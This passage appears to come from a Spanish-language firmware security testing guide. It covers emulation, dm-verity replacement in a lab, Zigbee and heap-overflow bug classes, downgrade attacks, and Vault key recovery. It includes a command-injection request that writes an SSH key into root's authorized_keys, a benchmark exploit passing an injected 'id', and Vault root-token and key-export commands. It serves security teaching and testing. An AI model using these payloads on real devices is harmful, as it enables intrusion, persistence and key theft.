sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Para MIPS (big-endian), se usa `qemu-mips`; para los binarios little-endian, se usaría `qemu-mipsel`.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Emulación de arquitectura ARM

Para los binarios ARM, el proceso es similar: se utiliza el emulador `qemu-arm`.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Emulación de sistema completo

Herramientas como [Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) y otras facilitan la emulación completa del firmware, automatizan el proceso y ayudan en el análisis dinámico.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>Reconstrucción de sistemas de archivos raíz divididos y verificados para la emulación

Si se puede leer el superbloque de SquashFS, pero los desplazamientos de los inodos, directorios o tablas de fragmentos son imposibles, no modifiques `unsquashfs` de inmediato. Realiza ingeniería inversa del binario de arranque inicial y reproduce el grafo de dispositivos de bloques que crea: los sistemas integrados pueden exponer una partición raíz nominal, pero construir el sistema de archivos real mediante una asignación `dm-linear` que añade sectores tomados de otra partición. Las comprobaciones que solo examinan el superbloque pueden dar resultado satisfactorio aunque todos los bloques de metadatos posteriores estén desplazados.<sup>[[11]](#references)</sup>

Reproduce exactamente la aritmética del firmware. En particular, determina si las longitudes están expresadas en bytes, sectores de 512 bytes o páginas de 4 KiB; reproduce los desplazamientos y truncamientos en su orden original, y ten en cuenta las regiones finales que dependen del banco en las disposiciones A/B. Por ejemplo, `(partition_bytes >> 12) << 3` primero trunca al límite de 4 KiB y solo entonces expresa el resultado en sectores de 512 bytes; si se sustituye por `partition_bytes // 512`, el área añadida puede desplazarse unos cuantos kilobytes y corromper todas las tablas SquashFS posteriores.<sup>[[11]](#references)</sup>

Un flujo de trabajo de validación útil es el siguiente:<sup>[[11]](#references)</sup>

1. Recupera el dispositivo de origen, el sector inicial y la longitud de cada segmento `dm-linear` del binario del verificador/init.
2. Concatena o asigna las extensiones sin cambiar la semántica de alineación.
3. Si la extracción sigue fallando, busca solo en una ventana pequeña alrededor del límite previsto y exige varias estructuras de metadatos válidas consecutivas, en lugar de aceptar únicamente un superbloque que parezca plausible.
4. Ejecuta `unsquashfs` sin modificar sobre la imagen reconstruida; recorrer correctamente todos los directorios y fragmentos es una prueba más sólida que `unsquashfs -stat`.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>Sustitución controlada por el analista de dm-verity

Cuando el analista controla el kernel de QEMU, el initramfs y los discos virtuales, se puede arrancar con una raíz modificada reemplazando el PID 1 de verificación del proveedor por un pequeño init enlazado estáticamente. Esto es una **sustitución de la cadena de arranque en laboratorio**, no una vulneración de dm-verity, su firma RSA, Secure Boot ni una clave sellada a un TPM.<sup>[[11]](#references)</sup>

El init de reemplazo debe imitar los pasos operativos de la ruta de arranque original: montar `devtmpfs`, llamar a `setsid()`, conectar `/dev/console` a los descriptores de archivo 0–2, montar `/proc` y `/sys`, esperar al dispositivo de bloques suministrado, montar la raíz modificada en modo de solo lectura, desmontar los pseud sistemas de archivos de la raíz antigua, mover el nuevo montaje a `/`, ejecutar `chroot` y usar `execve()` para iniciar el `/sbin/init` original del firmware. Desmontar `/dev`, `/proc` y `/sys` **antes de** `MS_MOVE` evita desmontar accidentalmente puntos de montaje que pertenecen a la nueva raíz.<sup>[[11]](#references)</sup>

Mantén el estado mutable del dispositivo separado de la raíz inmutable modificada. Una superposición qcow2 puede conservar el estado LVM del disco original, mientras que un segundo disco virtio de solo lectura proporciona el SquashFS editado:<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>Depuración del estado de la imagen sin conexión

Inspecciona el estado persistente fuera del huésped cuando los arranques lentos, los scripts de inicio destructivos o el registro poco fiable de la consola dificulten identificar el fallo. Nunca conectes una superposición que esté usando una VM en ejecución; exponla con `qemu-nbd`, limita la detección de LVM a la partición NBD prevista y desactiva el grupo de volúmenes antes de desconectarla.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

Para aislar fallos de forma reproducible, escribe archivos marcadores con marca de tiempo en un volumen escribible estable y verifícalos sin conexión; `/dev/kmsg`, las FIFO y las consolas transitorias pueden producir falsos negativos debido a la limitación de velocidad o a la terminación prematura de procesos. Compara también las interfaces exactas entre capas antes de modificar código no relacionado: `uname -r` frente a `/lib/modules/`, las características ext4 del disco frente a la configuración del kernel y la generación de `libGL` de Mesa frente a la ABI del controlador DRI y los nombres de controlador derivados de PCI. Un componente puede existir e incluso cargarse correctamente con `dlopen()`, pero seguir siendo inutilizable porque el consumidor espera una ABI diferente.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>Análisis dinámico en la práctica

En esta etapa, se utiliza para el análisis un entorno de dispositivo real o emulado. Es esencial mantener el acceso al shell del sistema operativo y al sistema de archivos. Es posible que la emulación no reproduzca a la perfección las interacciones con el hardware, por lo que a veces es necesario reiniciarla. El análisis debe volver a examinar el sistema de archivos, aprovechar las páginas web y los servicios de red expuestos, y explorar las vulnerabilidades del cargador de arranque. Las pruebas de integridad del firmware son fundamentales para identificar posibles vulnerabilidades de puertas traseras.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>Técnicas de análisis en tiempo de ejecución

El análisis en tiempo de ejecución consiste en interactuar con un proceso o binario en su entorno operativo y utilizar herramientas como gdb-multiarch, Frida y Ghidra para establecer puntos de interrupción e identificar vulnerabilidades mediante fuzzing y otras técnicas.

Para los objetivos integrados que no cuentan con un depurador completo, **copia un `gdbserver` vinculado estáticamente** al dispositivo y conéctate de forma remota:<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Mapeo de mensajes de Zigbee / coprocesador de radio

En los concentradores de IoT, la pila de RF suele estar dividida entre un **MCU de radio** y un proceso de espacio de usuario de Linux. Un flujo de trabajo útil consiste en mapear la ruta:<sup>[[8]](#references)</sup>

1. **Trama de RF** transmitida por el aire
2. **Analizador del lado del controlador** en el MCU de radio
3. **Texto serial/UART o protocolo TLV** reenviado a Linux (por ejemplo, `/dev/tty*`)
4. **Despachador de la aplicación** en el demonio principal
5. **Gestor específico del protocolo / máquina de estados**

Esta arquitectura crea dos objetivos de ingeniería inversa en lugar de uno. Si el controlador convierte las tramas binarias de radio en un protocolo textual como `Group,Command,arg1,arg2,...`, averigua lo siguiente:

- Los **grupos de mensajes** y las tablas de despacho
- Qué mensajes pueden proceder de la **red** y cuáles del propio controlador
- Los **campos discriminadores exactos específicos del fabricante** (por ejemplo, `manufacturer_code` y `cluster_command` de Zigbee)
- Qué gestores solo son accesibles durante las fases de **incorporación**, descubrimiento o descarga de firmware/modelos

En el caso específico de Zigbee, captura el tráfico de emparejamiento y comprueba si el dispositivo sigue utilizando la **clave de enlace** predeterminada `ZigBeeAlliance09`. Si es así, la captura del tráfico de incorporación puede revelar la **clave de red**. Los códigos de instalación de Zigbee 3.0 reducen esta exposición; por tanto, anota si el dispositivo probado realmente los exige.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>Gestores de protocolos específicos del fabricante y accesibilidad controlada por FSM

Los comandos Zigbee/ZCL específicos del fabricante suelen ser un objetivo más adecuado que los clústeres estandarizados, porque alimentan **código de análisis personalizado** y **FSM** internas cuya validación se ha probado menos.<sup>[[8]](#references)</sup>

Flujo de trabajo práctico:

- Haz ingeniería inversa del despachador de comandos hasta encontrar el **gestor exclusivo del fabricante**.
- Recupera las tablas de **estados**, **eventos**, **comprobaciones**, **acciones** y **estados siguientes** de la FSM.
- Identifica **estados transitorios** que avanzan automáticamente y ramas de reintento/error que finalmente restablecen o liberan el estado controlado por el atacante.
- Confirma qué intercambios legítimos del protocolo se requieren para colocar el daemon en el estado vulnerable, en lugar de suponer que siempre se puede acceder al controlador defectuoso.

En protocolos sensibles a la temporización, la reproducción de paquetes desde un framework de Python puede ser demasiado lenta. Un enfoque más fiable consiste en emular un dispositivo legítimo en hardware real (por ejemplo, un **nRF52840**) con una pila de protocolos de nivel comercial, para poder exponer los **endpoints**, **atributos** y tiempos de puesta en servicio correctos.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>Clase de errores de descargas fragmentadas en daemons integrados

En el firmware aparece una clase recurrente de errores en las **descargas fragmentadas de blobs/modelos/configuraciones**:<sup>[[8]](#references)</sup>

1. El **primer fragmento** (`offset == 0`) almacena `ctx->total_size` y asigna `malloc(total_size)`.
2. Los fragmentos posteriores solo validan campos **locales al paquete** controlados por el atacante, como `packet_total_size >= offset + chunk_len`.
3. La copia usa `memcpy(&ctx->buffer[offset], chunk, chunk_len)` sin comprobar el **tamaño original asignado**.

Esto permite que un atacante envíe:

- Un primer fragmento válido con un tamaño total declarado **pequeño** para forzar una asignación pequeña en el heap.
- Un fragmento posterior con el **desplazamiento esperado** , pero con un `chunk_len` mayor.
- Un tamaño falsificado y local al paquete que supere las comprobaciones recién realizadas y, aun así, desborde el búfer asignado originalmente.

Cuando la ruta vulnerable está detrás de la lógica de puesta en servicio, el exploit debe incluir suficiente **emulación del dispositivo** para llevar el objetivo al estado esperado de descarga de modelo o de blob antes de enviar los fragmentos malformados.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>Activadores de `free()` impulsados por el protocolo

En daemons integrados, la forma más sencilla de activar la explotación de metadatos del heap no suele ser «esperar a que se limpie», sino **forzar el propio manejo de errores del protocolo**:<sup>[[8]](#references)</sup>

- Envía fragmentos posteriores malformados para llevar la FSM a estados de **reintento** o **error** .
- Supera el umbral de reintentos para que el daemon **restablezca el contexto** y libere el búfer dañado.
- Usa este `free()` predecible para activar primitivas del asignador antes de que el proceso se bloquee por motivos ajenos.

Esto resulta especialmente útil contra asignadores **similares a musl/uClibc/dlmalloc** en Linux integrado, donde corromper los metadatos de los bloques puede convertir la lógica de unlink/unbin en una primitiva de escritura. Un patrón estable consiste en corromper un **campo de tamaño** para redirigir el recorrido del asignador hacia **bloques falsos preparados dentro del búfer desbordado**, en lugar de sobrescribir directamente los punteros reales de las bins y bloquear el proceso.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>Explotación de binarios y prueba de concepto

Desarrollar una prueba de concepto (PoC) para las vulnerabilidades identificadas requiere un conocimiento profundo de la arquitectura objetivo y programación en lenguajes de bajo nivel. Las protecciones del entorno de ejecución de binarios son poco frecuentes en sistemas integrados, pero, cuando están presentes, pueden ser necesarias técnicas como la programación orientada al retorno (ROP).

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>Notas sobre la explotación de fastbins en uClibc (Linux integrado)

- **Fastbins + consolidación:** uClibc usa fastbins similares a los de glibc. Una asignación grande posterior puede activar `__malloc_consolidate()`, por lo que cualquier bloque falso debe superar las comprobaciones (tamaño razonable, `fd = 0` y bloques circundantes considerados «en uso»).<sup>[[6]](#references)</sup>
- **Binarios no PIE bajo ASLR:** si ASLR está habilitado, pero el binario principal es **no PIE**, las direcciones de `.data/.bss` dentro del binario son estables. Puedes apuntar a una región que ya se asemeje a una cabecera válida de un bloque del heap para dirigir una asignación de fastbin a una **tabla de punteros a funciones**.
- **NUL que detiene el analizador:** al analizar JSON, un `\x00` en la carga útil puede detener el análisis y conservar los bytes posteriores controlados por el atacante para un pivote de pila o una cadena ROP.
- **Shellcode mediante `/proc/self/mem`:** una cadena ROP que llame a `open("/proc/self/mem")`, `lseek()` y `write()` puede colocar shellcode ejecutable en una asignación de memoria conocida y saltar hasta él.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>Sistemas operativos preparados para el análisis de firmware

Sistemas operativos como [AttifyOS](https://github.com/adi0x90/attifyos) y [EmbedOS](https://github.com/scriptingxss/EmbedOS) ofrecen entornos preconfigurados para probar la seguridad del firmware, equipados con las herramientas necesarias.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>Sistemas operativos preparados para analizar firmware

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS es una distribución diseñada para ayudarte a realizar evaluaciones de seguridad y pruebas de penetración en dispositivos del Internet de las cosas (IoT). Te ahorra mucho tiempo al ofrecer un entorno preconfigurado con todas las herramientas necesarias.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): sistema operativo basado en Ubuntu 18.04 para pruebas de seguridad de sistemas embebidos, con herramientas de análisis de seguridad de firmware preinstaladas.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>Ataques de degradación del firmware y mecanismos de actualización inseguros

Aunque un proveedor implemente comprobaciones de firmas criptográficas para las imágenes de firmware, **con frecuencia se omite la protección contra la reversión de versión (degradación)**. Cuando el cargador de arranque o de recuperación solo verifica la firma con una clave pública integrada, pero no compara la *versión* (ni un contador monotónico) de la imagen que se va a instalar, un atacante puede instalar legítimamente un **firmware más antiguo y vulnerable que todavía tiene una firma válida** y, por lo tanto, reintroducir vulnerabilidades ya corregidas.<sup>[[4]](#references)</sup>

Flujo de ataque habitual:

1. **Obtener una imagen antigua firmada**
   * Descargarla del portal público de descargas, la CDN o el sitio de soporte del proveedor.
   * Extraerla de aplicaciones móviles o de escritorio complementarias (por ejemplo, dentro de un APK de Android, en `assets/firmware/`).
   * Obtenerla de repositorios de terceros, como VirusTotal, archivos de Internet, foros, etc.
2. **Subir o servir la imagen al dispositivo** mediante cualquier canal de actualización expuesto:
   * Interfaz web, API de aplicación móvil, USB, TFTP, MQTT, etc.
   * Muchos dispositivos IoT de consumo exponen endpoints HTTP(S) *sin autenticación* que aceptan blobs de firmware codificados en Base64, los decodifican en el servidor y activan la recuperación o actualización.
3. Después de la degradación, explota una vulnerabilidad corregida en una versión más reciente (por ejemplo, un filtro contra la inyección de comandos que se añadió posteriormente).
4. Opcionalmente, vuelve a instalar la imagen más reciente o desactiva las actualizaciones para evitar que te detecten una vez que hayas conseguido persistencia.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>Ejemplo: inyección de comandos tras una degradación

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

En el firmware vulnerable (degradado), el parámetro `md5` se concatena directamente en un comando de shell sin saneamiento, lo que permite inyectar comandos arbitrarios (en este caso, habilitar el acceso root mediante claves SSH). Las versiones posteriores del firmware introdujeron un filtro básico de caracteres, pero la ausencia de protección contra la reversión hace que la corrección sea inútil.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>Extraer firmware de aplicaciones móviles

Muchos proveedores incluyen imágenes completas del firmware en sus aplicaciones móviles complementarias para que la aplicación pueda actualizar el dispositivo por Bluetooth/Wi-Fi. Estos paquetes suelen almacenarse sin cifrar en el APK/APEX, en rutas como `assets/fw/` o `res/raw/`. Herramientas como `apktool`, `ghidra` o incluso un simple `unzip` permiten extraer imágenes firmadas sin tocar el hardware físico.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>Elusión de la protección contra la reversión solo en el actualizador en diseños con ranuras A/B

Algunos proveedores sí implementan un **mecanismo incremental de seguridad** contra la instalación de versiones anteriores, pero solo dentro de la lógica del *actualizador* (por ejemplo, una rutina UDS por CAN, un comando de recuperación o un agente OTA en el espacio de usuario). Si más adelante el **gestor de arranque** solo comprueba la firma/CRC de la imagen y confía en la tabla de particiones o en los metadatos de las ranuras, aún es posible eludir la protección contra la reversión.<sup>[[7]](#references)</sup>

Diseño débil habitual:

- Los metadatos del firmware contienen tanto un descriptor de versión como un **contador monotónico de seguridad** .
- El actualizador compara el contador de la imagen con un valor almacenado en el almacenamiento persistente y rechaza las imágenes firmadas antiguas.
- El gestor de arranque **no** analiza ese contador y solo verifica el encabezado, el CRC y la firma antes de arrancar la ranura seleccionada.
- La activación de la ranura se almacena por separado en una tabla de particiones o en un contador de generación por ranura y **no está vinculada criptográficamente** al resumen exacto del firmware que se validó.

Esto crea una primitiva de **validar una imagen / arrancar otra** en sistemas de doble ranura. Si el atacante puede hacer que el actualizador marque la ranura B como el próximo destino de arranque usando una imagen firmada actual y, más tarde, puede sobrescribir la ranura B antes del reinicio, es posible que el gestor de arranque arranque la imagen revertida porque solo confía en los metadatos de ranura ya confirmados.

Patrón de abuso habitual:

1. Cargar un firmware **actual y firmado** en la ranura pasiva y ejecutar la rutina normal de validación/cambio para que el diseño marque esa ranura como la próxima activa.
2. **No reiniciar todavía**. Volver a entrar en la rutina de preparación/borrado de ranura durante la misma sesión.
3. Aprovechar la lógica obsoleta del estado de arranque o de selección de ranura para que el actualizador borre la **misma ranura física** que acaba de promover.
4. Escribir en esa ranura un firmware **antiguo, pero que aún esté firmado** .
5. Omitir la rutina de validación que aplica el contador y reiniciar directamente.
6. El gestor de arranque selecciona la ranura promovida, solo verifica la firma/integridad y arranca la imagen antigua.

Aspectos que conviene buscar al analizar mediante ingeniería inversa las implementaciones de actualización A/B:

- Selección de ranura basada en **indicadores del momento del arranque** que no se actualizan después de un cambio correcto.
- Una rutina del tipo `prepare_passive_slot()` que borra una ranura basándose en un estado obsoleto en lugar de en el **diseño confirmado actual**.
- Una función del tipo `part_write_layout()` que solo incrementa un **contador de generación** o activa una marca, y no almacena el hash de la imagen validada.
- Comprobaciones de protección contra retrocesos implementadas en el espacio de usuario o en el código del actualizador, pero **no** en las etapas de ROM, cargador de arranque o arranque seguro.
- Rutinas de borrado o recuperación que dejan la ranura marcada como arrancable incluso después de que su contenido se haya eliminado y reescrito.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Lista de comprobación para evaluar la lógica de actualización

* ¿Está adecuadamente protegida la comunicación y la autenticación del *punto de conexión de actualización* (TLS y autenticación)?
* ¿Compara el dispositivo los **números de versión** o un **contador monotónico contra la reversión** antes de flashear?
* ¿Se verifica la imagen dentro de una cadena de arranque seguro (por ejemplo, mediante firmas comprobadas por el código de la ROM)?
* ¿El **cargador de arranque aplica la misma protección contra retrocesos** que el actualizador, en lugar de limitarse a comprobar la firma o el CRC?
* ¿Están los metadatos de activación de la ranura **vinculados al resumen criptográfico o a la versión del firmware validado**, o se puede modificar una ranura después de promoverla?
* Una vez que se completa correctamente el cambio de ranura, ¿se fuerza el reinicio del dispositivo o siguen siendo accesibles las rutinas de actualización y borrado posteriores durante la misma sesión?
* ¿Realiza el código del espacio de usuario comprobaciones de coherencia adicionales (por ejemplo, del mapa de particiones permitido o del número de modelo)?
* ¿Reutilizan los flujos de actualización *parcial* o de *copia de seguridad* la misma lógica de validación?

> 💡  Si falta alguno de los elementos anteriores, es probable que la plataforma sea vulnerable a ataques de reversión.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Firmware vulnerable para practicar

Para practicar la detección de vulnerabilidades en el firmware, utiliza los siguientes proyectos de firmware vulnerable como punto de partida.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- El proyecto de firmware para routers vulnerables
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Router ARM muy vulnerable (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Máquina virtual de Azeria Labs 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Dispositivo IoT extremadamente vulnerable (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Compara una imagen IoT vulnerable con su versión corregida

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) proporciona imágenes sintéticas de Yocto `qemuarm64` con un perfil de dispositivo y una vulnerabilidad por imagen, además de versiones corregidas para compararlas.<sup>[[16]](#references)</sup> Son imágenes de laboratorio, **no son firmware de proveedores**: algunos casos derivados de radio transportan tramas de aplicación mediante MQTT o TCP en lugar de emular la radio.<sup>[[17]](#references)</sup> Ejecútalas únicamente en un entorno aislado y desechable; no expongas los puertos reenviados a redes no confiables.<sup>[[16]](#references)</sup>

Para probar una vulnerabilidad mediante regresión, crea una imagen y su gemela `-fixed`, arráncalas **de una en una**, y envía la misma entrada a cada una.<sup>[[17]](#references)[[18]](#references)</sup> La gemela corregida conserva el dispositivo y el servicio, pero elimina la vulnerabilidad objetivo.<sup>[[18]](#references)</sup> `--only-fixed` selecciona solo las imágenes corregidas, y `--firmware` limita la compilación a un ID exacto.<sup>[[19]](#references)</sup> Docker Compose compila la imagen Yocto; para arrancarla en el host se necesitan QEMU y `zstd`, o `scripts/run-qemu-docker.sh` en un host Linux con Docker.<sup>[[16]](#references)</sup>

Por ejemplo, desde la raíz del repositorio de pruebas comparativas, compara el caso de [inyección de comandos](../../pentesting-web/command-injection.md) del mantenimiento MQTT del enchufe inteligente.<sup>[[17]](#references)</sup> Arranca la imagen vulnerable en una terminal, luego ejecuta el cliente en otra; detén QEMU antes de arrancar la imagen corregida y repite la misma solicitud del cliente.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> El cliente usa el puerto MQTT reenviado al host `1883`; la respuesta vulnerable incluye `uid=0(root)`, mientras que la imagen corregida no debería ejecutar el `id` inyectado.<sup>[[17]](#references)[[18]](#references)</sup> Esto prueba la señal de explotación, no solo un hallazgo estático.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Para otros ID de imagen y clientes de prueba específicos de cada protocolo, consulta la guía de cargas útiles para dispositivos del proyecto de pruebas comparativas. Su caso de PLC sintético reenvía Modbus/TCP del invitado `502` al host `1502`; las páginas de [Modbus](../../network-services-pentesting/pentesting-modbus.md) y [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) explican los protocolos subyacentes.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Recuperación de claves de descifrado de firmware a partir del estado de KMS/Vault integrado

Cuando una imagen de actualización combina pequeños metadatos en texto claro con un blob grande de alta entropía, analiza primero el contenedor antes de intentar fuerza bruta:<sup>[[1]](#references)</sup>

- Vuelca encabezados, desplazamientos y límites de línea con `hexdump`, `xxd`, `strings -tx`, `base64 -d` y `binwalk -E`.
- `Salted__` suele indicar el formato `enc` de OpenSSL: los 8 bytes siguientes son la sal y los bytes restantes son el texto cifrado.
- Un campo Base64 que se decodifica en exactamente `256` bytes es un indicio sólido de que se trata de un texto cifrado RSA-2048 que cifra una contraseña o clave de sesión aleatoria del firmware.
- El material PGP separado en el mismo archivo suele proteger únicamente la autenticidad; no des por sentado que es el mecanismo de confidencialidad.

Si la búsqueda estática de claves (`grep`, `strings`, búsquedas de PEM/PGP) no da resultado, reconstruye la **ruta operativa de descifrado** en vez de limitarte a buscar claves privadas:

- Descompila el binario del actualizador o de administración y rastrea quién lee el blob cifrado, qué auxiliar o API lo descifra y qué nombre lógico de clave solicita.
- Busca el estado de KMS en el sistema de archivos raíz extraído (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`), además de los archivos de unidad y los scripts de inicio.
- Trata `vault operator unseal ...` en texto claro, las claves de recuperación, los tokens de arranque o los scripts locales de autoanulación del sellado de KMS como equivalentes a material de clave privada.

Si el dispositivo incluye el binario original de Vault y el backend de almacenamiento, suele ser más fácil reproducir ese entorno que volver a implementar los componentes internos de Vault:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Con acceso root al KMS clonado:

- Haz que las claves de tránsito se puedan exportar solo dentro del clon aislado: `vault write transit/keys/<name>/config exportable=true`
- Exporta la clave de descifrado: `vault read transit/export/encryption-key/<name>`
- Prueba la clave RSA recuperada con el par exacto de relleno/hash que usa el KMS. Un descifrado PKCS#1 v1.5 fallido y un descifrado OAEP predeterminado fallido **no** demuestran que la clave sea incorrecta; muchos flujos basados en Vault usan OAEP con SHA-256, mientras que las bibliotecas habituales usan SHA-1 de forma predeterminada.
- Si el payload comienza con `Salted__`, reproduce exactamente el KDF de OpenSSL del fabricante (`EVP_BytesToKey`, a menudo MD5 en dispositivos antiguos) antes de intentar descifrar AES-CBC.

Esto convierte el «firmware cifrado» en un problema más general: **recuperar las claves operativas del dispositivo y, después, reproducir sin conexión los parámetros exactos de desenvoltura y KDF**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Formación y certificaciones

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Cracking de firmware con Claude: habilidades de nivel sénior, autonomía de nivel júnior](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Metodología de pruebas de seguridad de firmware](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Hacking práctico de IoT: la guía definitiva para atacar el Internet de las cosas](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Explotación de vulnerabilidades de día cero en hardware abandonado: blog de Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Cómo un dispositivo inteligente de 20 $ me dio acceso a tu casa](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Ahora lo ves: ahora estás comprometido](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv: explotación del Tesla Wall Connector desde el conector del puerto de carga. Parte 2: cómo sortear la protección contra versiones anteriores](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Haz que parpadee: explotación por aire del puente Philips Hue](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [Obtener acceso root a Tesla OS en QEMU, parte 1: desempaquetado](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Documentación del kernel de Linux: dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [Obtener acceso root a Tesla OS en QEMU, parte 2: depuración y reparación](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Contraseñas de la BIOS de Dell: el cifrado XOR débil permite recuperarlas desde la memoria flash SPI (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn: herramientas para recuperar contraseñas de la BIOS de Dell](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security: repasando la piratería de hardware, parte 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Cómo y por qué hackeamos la cartera física Cypherock: la historia completa](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [README de IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [Escenarios y payloads de dispositivos nativos de IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [Guía de firmware y gemelos corregidos de IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
